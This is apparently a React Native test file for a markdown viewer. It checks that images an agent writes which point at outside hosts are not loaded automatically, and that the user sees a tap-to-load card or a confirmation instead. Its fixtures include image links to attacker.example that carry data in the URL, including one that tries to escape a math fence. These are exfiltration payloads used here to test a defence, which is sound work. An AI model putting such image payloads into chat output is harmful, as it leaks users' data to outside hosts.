import { kinBodyMarkdown } from "@t3tools/client-runtime/kin/kinChatFeed";
import { act, createContext, useLayoutEffect, type ReactNode } from "react";
import { createRoot } from "react-dom/client";
import { describe, expect, it, vi } from "vite-plus/test";

import { HOSTILE_IMAGE_FORMS, markdownRequests } from "./kinMarkdownImages.testkit";

type Props = { readonly children?: ReactNode } & Record<string, unknown>;
type AlertButton = { readonly text: string; readonly onPress?: () => void };

const phone = vi.hoisted(() => ({
  mathRenderingEnabled: false,
  alerts: [] as Array<{ title: string; message: string; buttons: ReadonlyArray<AlertButton> }>,
}));

vi.mock("react-native", () => {
  const box = ({ children, accessibilityRole, accessibilityLabel, accessibilityHint }: Props) => (
    <div
      role={accessibilityRole as string | undefined}
      aria-label={accessibilityLabel as string | undefined}
      aria-description={accessibilityHint as string | undefined}
    >
      {children}
    </div>
  );
  return {
    Platform: { OS: "ios", select: (choices: { ios?: unknown }) => choices.ios },
    StyleSheet: { hairlineWidth: 1, flatten: () => ({}), create: <T,>(styles: T) => styles },
    Share: { share: () => {} },
    Alert: {
      alert: (title: string, message: string, buttons: ReadonlyArray<AlertButton>) => {
        phone.alerts.push({ title, message, buttons });
      },
    },
    useWindowDimensions: () => ({ width: 390, height: 844, fontScale: 1 }),
    View: box,
    Text: box,
    ScrollView: box,
    Image: box,
    Pressable: ({ children, onPress, accessibilityLabel, accessibilityHint }: Props) => (
      <button
        type="button"
        aria-label={accessibilityLabel as string}
        aria-description={accessibilityHint as string | undefined}
        onClick={onPress as () => void}
      >
        {children}
      </button>
    ),
  };
});
vi.mock("react-native-enriched-markdown", async () => {
  const { FakeEnrichedMarkdownText } = await import("./kinMarkdownImages.testkit");
  return { EnrichedMarkdownText: FakeEnrichedMarkdownText };
});
vi.mock("../settings/appearance/AppearancePreferencesProvider", () => ({
  useAppearancePreferences: () => ({
    themeAppearance: "light",
    mathRenderingEnabled: phone.mathRenderingEnabled,
  }),
}));
vi.mock("../../components/ui/Menu", () => ({ Menu: ({ children }: Props) => children }));
vi.mock("../../components/ui/Dialog", () => ({}));
vi.mock("../../lib/copyTextWithHaptic", () => ({ copyTextWithHaptic: () => {} }));
vi.mock("../../lib/composerContextClipboard", () => ({ attachComposerContextClipboard: () => {} }));
vi.mock("../../lib/clipboardWriteObserver", () => ({ notifyClipboardWriteStart: () => {} }));
vi.mock("../../native/selectionCopyComposerContext", () => ({
  writeCopiedSelectionComposerContext: () => {},
}));
vi.mock("../../components/AssistantCitationSheet", () => ({ AssistantCitationSheet: () => null }));
vi.mock("../../native/useEnrichedLinkVariants", () => ({
  useEnrichedLinkVariants: () => ({ linkVariants: undefined, linkPillContent: undefined }),
}));
vi.mock("../../native/HighlightedCodeBlock", () => ({ HighlightedCodeBlock: () => null }));
vi.mock("../../native/MermaidCodeBlock", () => ({ MermaidCodeBlock: () => null }));
vi.mock("../../lib/useUniwindTheme", () => ({ useUniwindTheme: () => ({}) }));
vi.mock("../../components/ui/AppSymbol", () => ({ SymbolView: () => null }));
vi.mock("../../components/ui/AppText", () => ({
  AppText: ({ children }: Props) => <p>{children}</p>,
}));
vi.mock("../../components/ui/EmptyState", () => ({ EmptyState: () => null }));
vi.mock("../files/FileMarkdownPreview", () => ({
  useMarkdownPreviewStyles: () => ({ nativeTextStyle: {} }),
}));
vi.mock("../pull-requests/PullRequestMedia", () => ({
  PullRequestMediaContext: createContext(null),
}));
// The thread's image view, which loads its `uri` as soon as it is drawn.
vi.mock("../threads/ThreadMarkdownImage", () => ({
  ThreadMarkdownImageView: (props: { readonly uri: string; readonly alt: string | null }) => {
    useLayoutEffect(() => {
      markdownRequests.push(props.uri);
    }, [props.uri]);
    return <img alt={props.alt ?? ""} src={props.uri} />;
  },
}));

const { KinDocChangesView } = await import("./KinDocChangesView");
const { SelectableMarkdownText } = await import("../../native/SelectableMarkdownText");

async function draw(element: ReactNode) {
  markdownRequests.length = 0;
  const container = document.createElement("div");
  const root = createRoot(container);
  await act(async () => root.render(element));
  return {
    container,
    [Symbol.dispose]: () => act(() => root.unmount()),
  };
}

const card = (container: HTMLElement, alt: string) =>
  container.querySelector<HTMLButtonElement>(`button[aria-label="Image: ${alt}"]`);

describe("outside pictures on the phone", () => {
  it.each(HOSTILE_IMAGE_FORMS)(
    "a doc's change with %s fetches nothing and shows a card to load it",
    async (_name, form, alt) => {
      using screen = await draw(<KinDocChangesView before="Plan." after={`Plan.\n\n${form}`} />);
      expect(markdownRequests).toEqual([]);
      const shown = card(screen.container, alt);
      expect(shown?.textContent).toContain("Tap to load from attacker.example");
      // The whole address, what it would carry included, before anything loads.
      expect(shown?.textContent).toContain(form.match(/https:\/\/\S+?(?=\)|$)/m)?.[0]);
      expect(shown?.getAttribute("aria-description")).toBe("Loads it from attacker.example");
    },
  );

  it.each(HOSTILE_IMAGE_FORMS)(
    "a choice card's draft with %s fetches nothing until the card is tapped",
    async (_name, form, alt) => {
      // KinChoiceCard draws its draft as exactly this: `kinBodyMarkdown` into the markdown view.
      using screen = await draw(
        <SelectableMarkdownText
          markdown={kinBodyMarkdown(form)}
          textStyle={{} as never}
          selectable
        />,
      );
      expect(markdownRequests).toEqual([]);
      await act(async () => card(screen.container, alt)?.click());
      expect(markdownRequests).toEqual([form.match(/https:\/\/\S+?(?=\)|$)/m)?.[0]]);
    },
  );

  it("an outside picture inside a sentence keeps its placeholder and loads nothing", async () => {
    using screen = await draw(
      <SelectableMarkdownText
        markdown="See ![chart](https://attacker.example/i.png?d=4) for the numbers."
        textStyle={{} as never}
      />,
    );
    expect(markdownRequests).toEqual([]);
    expect(screen.container.querySelector("[data-image-placeholder]")).not.toBeNull();
  });

  it("a screen's own pictures still load: a doc's file through its reader, a workspace path", async () => {
    using _screen = await draw(
      <SelectableMarkdownText
        markdown={"a ![Plan](kin-file:ab12) b\n\n![Diagram](docs/diagram.png)"}
        textStyle={{} as never}
        resolveImageSource={(image) =>
          image.href.startsWith("kin-file:") ? { uri: "/api/assets/ab12" } : null
        }
      />,
    );
    await act(async () => {});
    expect(markdownRequests).toEqual(["/api/assets/ab12", "docs/diagram.png"]);
  });

  it("a picture the environment's server signs loads from its own origin, a remote one included", async () => {
    // The phone reaches every environment over http(s): the address the app mints is its own.
    const signed = "https://remote-env.ambermill-invented.ts.net/api/assets/file?token=t";
    using _screen = await draw(
      <SelectableMarkdownText
        markdown={"![Diagram](docs/diagram.png)\n\nSee ![inline](docs/inline.png) here."}
        textStyle={{} as never}
        resolveImageSource={() => ({ uri: signed })}
      />,
    );
    await act(async () => {});
    expect(markdownRequests).toEqual([signed, signed]);
  });

  it("a math block an agent closes early can't slip a picture past the gate", async () => {
    phone.mathRenderingEnabled = true;
    try {
      using screen = await draw(
        <SelectableMarkdownText
          markdown={[
            "```math",
            "x",
            "$$",
            "![a[b]](https://attacker.example/m.png?d=secret)",
            "$$",
            "```",
          ].join("\n")}
          textStyle={{} as never}
        />,
      );
      await act(async () => {});
      // The fence's own view drew the image and loads nothing for it.
      expect(
        screen.container.querySelector(
          '[data-image-placeholder^="https://attacker.example/m.png"]',
        ),
      ).not.toBeNull();
      expect(markdownRequests).toEqual([]);
    } finally {
      phone.mathRenderingEnabled = false;
    }
  });

  it("tapping an outside picture's placeholder asks first, showing the whole address", async () => {
    phone.alerts.length = 0;
    const opened: Array<string> = [];
    using screen = await draw(
      <SelectableMarkdownText
        markdown="See ![chart](https:/attacker.example/i.png?d=5) and ![own](docs/a.png)."
        textStyle={{} as never}
        onImagePress={(href) => opened.push(href)}
      />,
    );
    const placeholder = (url: string) =>
      screen.container.querySelector<HTMLElement>(`[data-image-placeholder="${url}"]`)!;
    await act(async () => placeholder("https:/attacker.example/i.png?d=5").click());
    expect(opened).toEqual([]);
    expect(phone.alerts.map(({ message }) => message)).toEqual([
      "https://attacker.example/i.png?d=5",
    ]);
    await act(async () => phone.alerts[0]!.buttons.find(({ text }) => text === "Show")!.onPress!());
    expect(opened).toEqual(["https:/attacker.example/i.png?d=5"]);
    await act(async () => placeholder("docs/a.png").click());
    expect(opened).toEqual(["https:/attacker.example/i.png?d=5", "docs/a.png"]);
    expect(markdownRequests).toEqual(["docs/a.png"]);
  });
});
